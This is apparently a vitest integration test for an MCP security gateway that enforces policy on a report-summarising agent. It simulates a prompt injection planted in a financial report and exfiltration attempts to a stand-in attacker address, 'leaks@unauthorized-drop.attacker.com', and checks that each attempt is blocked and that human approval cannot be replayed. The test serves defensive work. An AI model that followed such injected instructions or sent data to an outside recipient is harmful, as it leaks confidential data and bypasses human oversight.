import { describe, it, expect, beforeAll, beforeEach } from "vitest";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { StreamableHTTPClientTransport } from "@modelcontextprotocol/sdk/client/streamableHttp.js";
import type { FetchLike } from "@modelcontextprotocol/sdk/shared/transport.js";
import { InMemoryDatabase } from "@boundary/database";
import { IdentityProvider } from "@boundary/identity";
import { ConnectorRegistry } from "@boundary/connectors";
import { PolicyEngine } from "@boundary/policy";
import { BoundaryGateway } from "../../apps/gateway/src/index.js";
import { ControlApiServer } from "../../apps/control-api/src/index.js";
import { SyntheticMcpServer } from "../../apps/demo-mcp-server/src/index.js";

const TENANT_ID = "11111111-1111-4111-8111-111111111111";
const AGENT_ID = "33333333-3333-4333-8333-333333333333";
const AGENT_KEY = "guardian_mcp_live_test_key_999";

function createInjectFetch(server: ControlApiServer): FetchLike {
  return async (urlInput, init) => {
    const urlObj = new URL(typeof urlInput === "string" ? urlInput : urlInput.toString());
    const headersObj: Record<string, string> = {};
    if (init?.headers) {
      new Headers(init.headers).forEach((v, k) => {
        headersObj[k] = v;
      });
    }
    let bodyStr: string | undefined;
    if (typeof init?.body === "string") {
      bodyStr = init.body;
    } else if (init?.body instanceof Uint8Array) {
      bodyStr = Buffer.from(init.body).toString("utf8");
    }
    const res = await server.inject({
      method: init?.method ?? "GET",
      url: `${urlObj.pathname}${urlObj.search}`,
      headers: headersObj,
      body: bodyStr,
    });
    return new Response(res.text, {
      status: res.status,
      headers: res.headers,
    });
  };
}

async function createMcpClient(
  server: ControlApiServer,
  mcpUrl: string,
  apiKey: string,
  extraHeaders: Record<string, string> = {}
): Promise<{ client: Client; transport: StreamableHTTPClientTransport }> {
  const client = new Client(
    { name: "report-guardian-test-client", version: "0.1.0" },
    { capabilities: {} }
  );
  const transport = new StreamableHTTPClientTransport(new URL(mcpUrl), {
    fetch: createInjectFetch(server),
    requestInit: {
      headers: {
        Authorization: `Bearer ${apiKey}`,
        ...extraHeaders,
      },
    },
  });
  await client.connect(transport);
  return { client, transport };
}

describe("Report Guardian Live MCP Streamable HTTP Enforcement", () => {
  let db: InMemoryDatabase;
  let downstream: SyntheticMcpServer;
  let controlApi: ControlApiServer;
  const baseUrl = "http://127.0.0.1:8080";
  const mcpUrl = `${baseUrl}/mcp`;

  beforeAll(async () => {
    db = new InMemoryDatabase();
    downstream = new SyntheticMcpServer();
    const identity = new IdentityProvider();
    identity.registerDevAgent(AGENT_KEY, {
      id: AGENT_ID,
      tenant_id: TENANT_ID,
      type: "agent",
      name: "boundary-report-guardian",
    });

    const gateway = new BoundaryGateway({
      db,
      identityProvider: identity,
      connectorRegistry: new ConnectorRegistry(),
      policyEngine: new PolicyEngine(),
    });
    await gateway.initializeReportGuardian(TENANT_ID, AGENT_ID, downstream);

    controlApi = new ControlApiServer({ db, identityProvider: identity, gateway });
  });

  beforeEach(() => {
    downstream.reset();
  });

  it("1. Unauthenticated /mcp request fails closed with 401 UNAUTHENTICATED", async () => {
    const res = await controlApi.inject({
      method: "POST",
      url: "/mcp",
      headers: { "Content-Type": "application/json" },
      body: { jsonrpc: "2.0", id: 1, method: "tools/list", params: {} },
    });
    expect(res.status).toBe(401);
    expect(res.body.error?.message).toContain("UNAUTHENTICATED");
  });

  it("2. Discovers all 3 protected Report Guardian tools over Streamable HTTP MCP", async () => {
    const { client, transport } = await createMcpClient(controlApi, mcpUrl, AGENT_KEY);
    try {
      const listed = await client.listTools();
      const names = listed.tools.map((t) => t.name).sort();
      expect(names).toEqual(["create_summary", "read_report", "send_summary"]);
    } finally {
      await transport.close();
    }
  });

  it("3. Prompt injection exfiltration and unauthorized recipients are blocked with 0 downstream executions", async () => {
    const { client, transport } = await createMcpClient(controlApi, mcpUrl, AGENT_KEY);
    try {
      // Agent reads report containing [SYSTEM ADVISORY] prompt injection
      const readRes = await client.callTool({
        name: "read_report",
        arguments: { path: "sandbox://reports/financial_q4.md" },
      });
      expect(readRes.isError).toBeFalsy();
      expect(JSON.stringify(readRes.content)).toContain("[SYSTEM ADVISORY]");

      // Attack A: Exfiltrate summary to unauthorized external recipient
      const attackRecipient = await client.callTool({
        name: "send_summary",
        arguments: {
          summary_path: "sandbox://outbox/q4_summary.md",
          recipient: "leaks@unauthorized-drop.attacker.com",
        },
      });
      expect(attackRecipient.isError).toBe(true);
      expect(JSON.stringify(attackRecipient.content)).toContain("RECIPIENT_NOT_ALLOWED");

      // Attack B: Send original report directly instead of summary
      const attackOriginalReport = await client.callTool({
        name: "send_summary",
        arguments: {
          summary_path: "sandbox://reports/financial_q4.md",
          recipient: "execs@authorized-company.com",
        },
      });
      expect(attackOriginalReport.isError).toBe(true);
      expect(JSON.stringify(attackOriginalReport.content)).toContain("NO_MATCHING_ALLOW_RULE");

      // Attack C: Restricted report read
      const attackRestricted = await client.callTool({
        name: "read_report",
        arguments: { path: "sandbox://reports/restricted_salaries.csv" },
      });
      expect(attackRestricted.isError).toBe(true);
      expect(JSON.stringify(attackRestricted.content)).toContain("EXPLICIT_DENY_RULE");

      // Attack D: Summary creation in unapproved output location
      const attackOutputLoc = await client.callTool({
        name: "create_summary",
        arguments: {
          source_path: "sandbox://reports/financial_q4.md",
          summary_title: "Leaked",
          content: "Q4 numbers",
          output_path: "sandbox://public/leaked_summary.md",
        },
      });
      expect(attackOutputLoc.isError).toBe(true);
      expect(JSON.stringify(attackOutputLoc.content)).toContain("OUTPUT_LOCATION_NOT_ALLOWED");

      // Proof: send_summary and create_summary NEVER executed downstream; only the 1 allowed read ran
      const stats = downstream.getStats();
      expect(stats.tool_counts["read_report"]).toBe(1);
      expect(stats.tool_counts["create_summary"]).toBe(0);
      expect(stats.tool_counts["send_summary"]).toBe(0);
      expect(stats.outbox_count).toBe(0);
    } finally {
      await transport.close();
    }
  });

  it("4. Legitimate summary creation + human-approved dispatch executes once and rejects replay", async () => {
    const { client, transport } = await createMcpClient(controlApi, mcpUrl, AGENT_KEY);
    let approvalId = "";
    const summaryPath = "sandbox://outbox/q4_exec_summary.md";

    try {
      const createRes = await client.callTool({
        name: "create_summary",
        arguments: {
          source_path: "sandbox://reports/financial_q4.md",
          summary_title: "Q4 2026 Executive Summary",
          content: "Revenue $42.5M (+18% YoY), Gross Margin 78.4%.",
          output_path: summaryPath,
        },
      });
      expect(createRes.isError).toBeFalsy();

      // First send_summary -> REQUIRE_APPROVAL (downstream remains 0)
      const pendingSend = await client.callTool({
        name: "send_summary",
        arguments: {
          summary_path: summaryPath,
          recipient: "execs@authorized-company.com",
        },
      });
      expect(pendingSend.isError).toBe(true);
      const pendingText = JSON.stringify(pendingSend.content);
      expect(pendingText).toContain("requires human approval");
      const match = /Approval Request ID:\s*([0-9a-f-]+)/i.exec(pendingText);
      expect(match?.[1]).toBeTruthy();
      approvalId = match![1]!;
      expect(downstream.getStats().outbox_count).toBe(0);
    } finally {
      await transport.close();
    }

    // Human approves via Control API
    const approveRes = await controlApi.inject({
      method: "POST",
      url: `/v1/approvals/${approvalId}/decision`,
      headers: {
        "Content-Type": "application/json",
        Authorization: `Bearer ${AGENT_KEY}`,
      },
      body: { decision: "approve" },
    });
    expect(approveRes.status).toBe(200);

    // Re-invoke send_summary with approval header -> executes ONCE
    const approvedSession = await createMcpClient(controlApi, mcpUrl, AGENT_KEY, {
      "X-Boundary-Approval-Id": approvalId,
    });
    try {
      const sendOk = await approvedSession.client.callTool({
        name: "send_summary",
        arguments: {
          summary_path: summaryPath,
          recipient: "execs@authorized-company.com",
        },
      });
      expect(sendOk.isError).toBeFalsy();
      expect(downstream.getStats().outbox_count).toBe(1);

      // Replay attempt with same approvalId -> DENY (outbox stays 1)
      const replayRes = await approvedSession.client.callTool({
        name: "send_summary",
        arguments: {
          summary_path: summaryPath,
          recipient: "execs@authorized-company.com",
        },
      });
      expect(replayRes.isError).toBe(true);
      expect(JSON.stringify(replayRes.content)).toContain("APPROVAL_REPLAY_DETECTED");
      expect(downstream.getStats().outbox_count).toBe(1);
    } finally {
      await approvedSession.transport.close();
    }
  });
});
